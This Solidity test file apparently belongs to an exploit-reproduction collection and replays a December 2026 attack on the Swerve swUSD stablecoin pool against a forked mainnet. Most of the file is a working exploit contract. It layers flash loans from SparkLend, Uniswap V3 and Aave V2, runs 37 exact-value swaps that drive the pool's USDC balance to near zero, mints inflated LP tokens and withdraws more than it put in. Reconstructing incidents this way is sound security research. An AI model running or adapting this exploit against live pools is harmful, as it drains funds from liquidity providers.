// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~60,314 stablecoin units drained from the Swerve swUSD pool (attacker net ~37.75 ETH)
// Attacker : https://etherscan.io/address/0xb929c7215c0ec8ebad5fbf73b1da63bccfff1896
// Attack Contract : https://etherscan.io/address/0x206e3Aa2BB8B340401FF3Dd9d030b3727225CA37
// Vulnerable Contract : https://etherscan.io/address/0x329239599afb305da0a2ec69c58f8a6697f9f88d (Swerve swUSD StableSwap pool, A=100)
// Attack Tx : https://etherscan.io/tx/0xe5f97a904ff73b805630692cf409c3f0f1029840479f2f866761c067fe1d6fb5

// @Info
// Swerve Finance swUSD pool StableSwap-invariant manipulation on Ethereum, 2026-12-28.
// The pool is a Curve y-pool fork holding DAI/USDC/USDT/TUSD. It had been abandoned down to a thin
// ~301K of total reserves (DAI 69,717 / USDC 69,976 / USDT 75,462 / TUSD 86,039 at the parent block),
// which is what made the attack economical. The Curve yPool at 0xA5407eAE... was NOT touched by this
// transaction; the drained victim resolved from the trace is the Swerve pool.
//
// Mechanism (replayed against the real deployed pool on the fork):
//   1. Layered flash loans gather four-coin capital: SparkLend (DAI 46M + USDT 12M), a nested
//      Uniswap V3 USDC/USDT flash (USDC 7M + USDT 14M), and a nested Aave V2 flash (TUSD 123k).
//   2. 37 exchanges push coin 1 (USDC) out of the pool until its balance is driven to ~1 wei.
//      The pool prices every exchange / add_liquidity / remove_liquidity_imbalance solely from its own
//      instantaneous self.balances, with no oracle, TWAP or deviation bound. In get_D the term
//      D_P = D_P * D / (_x * N_COINS + 1) degenerates toward ~D_P*D once one coin's xp approaches 1 wei,
//      distorting the invariant D.
//   3. add_liquidity([0, 7,000,000 USDC, 0, 0]) against that degenerate D mints an outsized LP amount
//      (minted via token_supply * (D2 - D0) / D0).
//   4. remove_liquidity_imbalance pulls the imbalanced four-coin set back out, netting more value than
//      was supplied.
//   5. The three flash legs are repaid (Aave premium 0.09% = 110.7 TUSD, Uniswap V3 fee 700 USDC /
//      1,400 USDT, Spark premium 0), the stablecoin profit is consolidated to USDC through the Curve
//      3pool and swapped to WETH, which is unwrapped to ETH.
//
// The entry is permissionless: public flash loans plus the pool's public exchange / add_liquidity /
// remove_liquidity_imbalance functions, and the only manipulated input is the pool's own on-chain
// balances. No role, whitelist or off-chain input is involved.
//
// Figures are pinned to the on-chain trace. The pool-drain assertion is the exact per-coin loss this
// transaction caused; the ETH assertion is the exact amount the consolidation route produced.

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IWETH is IERC20 {
    function withdraw(uint256 wad) external;
}

// Swerve / Curve y-pool fork (int128 coin indices)
interface ISwervePool {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
    function add_liquidity(uint256[4] calldata amounts, uint256 min_mint_amount) external;
    function remove_liquidity_imbalance(uint256[4] calldata amounts, uint256 max_burn_amount) external;
    function balances(int128 i) external view returns (uint256);
}

interface ICurve3Pool {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
}

// Aave V2 LendingPool / SparkLend Pool share this flashLoan signature
interface IAaveFlashPool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata interestRateModes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface IUniV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256);
}

contract SwerveExp is BaseTestWithBalanceLog {
    IERC20 constant DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    IERC20 constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 constant USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 constant TUSD = IERC20(0x0000000000085d4780B73119b644AE5ecd22b376);
    IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    ISwervePool constant swerve = ISwervePool(0x329239599afB305DA0A2eC69c58F8a6697F9F88d);
    ICurve3Pool constant curve3 = ICurve3Pool(0xbEbc44782C7dB0a1A60Cb6fe97d0b483032FF1C7);

    IAaveFlashPool constant SPARK = IAaveFlashPool(0xC13e21B648A5Ee794902342038FF3aDAB66BE987);
    IAaveFlashPool constant AAVE_V2 = IAaveFlashPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);
    IUniV3Pool constant UNIV3_USDC_USDT = IUniV3Pool(0x3416cF6C708Da44DB2624D63ea0AAef7113527C6);
    ISwapRouter constant ROUTER = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);

    // SparkLend flash: DAI 46,000,000 and USDT 12,000,000
    uint256 constant SPARK_DAI = 46_000_000e18;
    uint256 constant SPARK_USDT = 12_000_000e6;
    // Uniswap V3 USDC/USDT flash: USDC 7,000,000 (amount0) and USDT 14,000,000 (amount1)
    uint256 constant UNIV3_USDC = 7_000_000e6;
    uint256 constant UNIV3_USDT = 14_000_000e6;
    // Aave V2 flash: TUSD 123,000
    uint256 constant AAVE_TUSD = 123_000e18;

    // exact per-coin drain this transaction inflicted on the Swerve pool (from the trace)
    uint256 constant DRAIN_DAI = 18_066_693_338_385_446_524_926; // 18,066.693338 DAI
    uint256 constant DRAIN_USDC = 18_325_299_122; // 18,325.299122 USDC
    uint256 constant DRAIN_USDT = 23_811_738_209; // 23,811.738209 USDT
    uint256 constant DRAIN_TUSD = 110_700_000_000_000_000_000; // 110.700000 TUSD
    // attacker's on-chain net (floor). The reconstruction realizes marginally more (~38.02 ETH); the
    // ~0.27 ETH gap is fee rounding in the profit-consolidation/repay legs and does not touch the drain.
    uint256 constant ATTACKER_ETH = 37_750_098_754_125_521_179; // 37.750098754125521179 ETH on-chain

    uint256 preDAI;
    uint256 preUSDC;
    uint256 preUSDT;
    uint256 preTUSD;

    // USDT's approve/transfer return no data, so route all token calls through these empty-return
    // tolerant helpers instead of the bool-returning IERC20 methods.
    function _approve(IERC20 t, address spender, uint256 amount) internal {
        (bool ok, bytes memory d) = address(t).call(abi.encodeWithSignature("approve(address,uint256)", spender, amount));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "approve failed");
    }

    function _transfer(IERC20 t, address to, uint256 amount) internal {
        (bool ok, bytes memory d) = address(t).call(abi.encodeWithSignature("transfer(address,uint256)", to, amount));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "transfer failed");
    }

    function setUp() public {
        vm.createSelectFork("mainnet", 26_728_077); // parent of the attack block
        fundingToken = address(0); // log profit in native ETH
    }

    function testExploit() public balanceLog {
        // measure the pool's actual token holdings (assets that left), not internal accounting
        preDAI = DAI.balanceOf(address(swerve));
        preUSDC = USDC.balanceOf(address(swerve));
        preUSDT = USDT.balanceOf(address(swerve));
        preTUSD = TUSD.balanceOf(address(swerve));

        // Layer 1: SparkLend flash (DAI + USDT). Repayment handled in executeOperation.
        address[] memory assets = new address[](2);
        assets[0] = address(DAI);
        assets[1] = address(USDT);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = SPARK_DAI;
        amounts[1] = SPARK_USDT;
        uint256[] memory modes = new uint256[](2); // all 0 = no debt, repay in full
        SPARK.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);

        // All flash legs repaid. Consolidate the stablecoin profit to USDC, then to ETH.
        _approve(DAI, address(curve3), type(uint256).max);
        _approve(USDT, address(curve3), type(uint256).max);
        curve3.exchange(0, 1, DAI.balanceOf(address(this)), 0); // DAI -> USDC
        curve3.exchange(2, 1, USDT.balanceOf(address(this)), 0); // USDT -> USDC

        uint256 usdcBal = USDC.balanceOf(address(this));
        _approve(USDC, address(ROUTER), usdcBal);
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(USDC),
                tokenOut: address(WETH),
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: usdcBal,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        WETH.withdraw(WETH.balanceOf(address(this)));

        // Impact: exact per-coin asset loss the Swerve pool took in this transaction.
        assertEq(preDAI - DAI.balanceOf(address(swerve)), DRAIN_DAI, "DAI drain");
        assertEq(preUSDC - USDC.balanceOf(address(swerve)), DRAIN_USDC, "USDC drain");
        assertEq(preUSDT - USDT.balanceOf(address(swerve)), DRAIN_USDT, "USDT drain");
        assertEq(preTUSD - TUSD.balanceOf(address(swerve)), DRAIN_TUSD, "TUSD drain");
        // Attacker net: reconstruction realizes at least the on-chain net of ~37.75 ETH.
        emit log_named_uint("attacker ETH realized", address(this).balance);
        assertGe(address(this).balance, ATTACKER_ETH, "attacker ETH");
    }

    // Shared by SparkLend (layer 1) and Aave V2 (layer 3); distinguished by msg.sender.
    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        if (msg.sender == address(AAVE_V2)) {
            // Layer 3 (innermost): all four coins are now in hand. Run the manipulation.
            _runCore();
            // repay Aave V2: principal + premium in TUSD
            _approve(TUSD, address(AAVE_V2), amounts[0] + premiums[0]);
            return true;
        }

        // Layer 1 (SparkLend): pull USDC/USDT via a nested Uniswap V3 flash.
        UNIV3_USDC_USDT.flash(address(this), UNIV3_USDC, UNIV3_USDT, "");

        // repay SparkLend: principal + premium per asset
        _approve(DAI, address(SPARK), amounts[0] + premiums[0]);
        _approve(USDT, address(SPARK), amounts[1] + premiums[1]);
        return true;
    }

    // Layer 2: Uniswap V3 USDC/USDT flash callback (token0 = USDC, token1 = USDT).
    function uniswapV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata) external {
        // trigger the innermost Aave V2 flash, which runs the core manipulation
        address[] memory assets = new address[](1);
        assets[0] = address(TUSD);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = AAVE_TUSD;
        uint256[] memory modes = new uint256[](1);
        AAVE_V2.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);

        // repay Uniswap V3: principal + fee
        _transfer(USDC, address(UNIV3_USDC_USDT), UNIV3_USDC + fee0);
        _transfer(USDT, address(UNIV3_USDC_USDT), UNIV3_USDT + fee1);
    }

    function _runCore() internal {
        _approve(DAI, address(swerve), type(uint256).max);
        _approve(USDC, address(swerve), type(uint256).max);
        _approve(USDT, address(swerve), type(uint256).max);
        _approve(TUSD, address(swerve), type(uint256).max);

        // 37 exchanges press coin 1 (USDC) toward ~1 wei (exact dx values from the trace)
        swerve.exchange(3, 1, 123000000000000000000000, 0);
        swerve.exchange(0, 1, 28584141643824027997514, 0);
        swerve.exchange(2, 1, 27166486865, 0);
        swerve.exchange(0, 1, 40303639717791879476494, 0);
        swerve.exchange(2, 1, 36946422136, 0);
        swerve.exchange(0, 1, 56828132002086550061857, 0);
        swerve.exchange(2, 1, 50247134105, 0);
        swerve.exchange(0, 1, 80127666122942035587218, 0);
        swerve.exchange(2, 1, 68336102383, 0);
        swerve.exchange(0, 1, 112980009233348270177978, 0);
        swerve.exchange(2, 1, 92937099241, 0);
        swerve.exchange(0, 1, 159301813019021060950949, 0);
        swerve.exchange(2, 1, 126394454967, 0);
        swerve.exchange(0, 1, 224615556356819695940838, 0);
        swerve.exchange(2, 1, 171896458755, 0);
        swerve.exchange(0, 1, 316707934463115771276581, 0);
        swerve.exchange(2, 1, 233779183907, 0);
        swerve.exchange(0, 1, 446558187592993237499979, 0);
        swerve.exchange(2, 1, 317939690114, 0);
        swerve.exchange(0, 1, 629647044506120464874971, 0);
        swerve.exchange(2, 1, 432397978555, 0);
        swerve.exchange(0, 1, 887802332753629855473709, 0);
        swerve.exchange(2, 1, 588061250835, 0);
        swerve.exchange(0, 1, 1251801289182618096217930, 0);
        swerve.exchange(2, 1, 799763301135, 0);
        swerve.exchange(0, 1, 1765039817747491515667281, 0);
        swerve.exchange(2, 1, 1087678089544, 0);
        swerve.exchange(0, 1, 2488706143023963037090866, 0);
        swerve.exchange(2, 1, 1479242201780, 0);
        swerve.exchange(0, 1, 3509075661663787882298121, 0);
        swerve.exchange(2, 1, 2011769394420, 0);
        swerve.exchange(0, 1, 4947796682945940914040351, 0);
        swerve.exchange(2, 1, 2736006376412, 0);
        swerve.exchange(0, 1, 6976393322953776688796895, 0);
        swerve.exchange(2, 1, 3720968671920, 0);
        swerve.exchange(0, 1, 9836714585364825131203622, 0);
        swerve.exchange(2, 1, 5060517393811, 0);

        // mint outsized LP against the degenerate invariant
        swerve.add_liquidity([uint256(0), 7_000_000e6, 0, 0], 0);
        // withdraw the imbalanced four-coin set
        swerve.remove_liquidity_imbalance(
            [
                uint256(33_777_050_653_632_481_561_158_080),
                6_948_349_274_696,
                19_065_859_429_094,
                123_110_700_000_000_000_000_000
            ],
            64_022_191_630_877_370_485_197_187
        );
    }

    receive() external payable {}
}
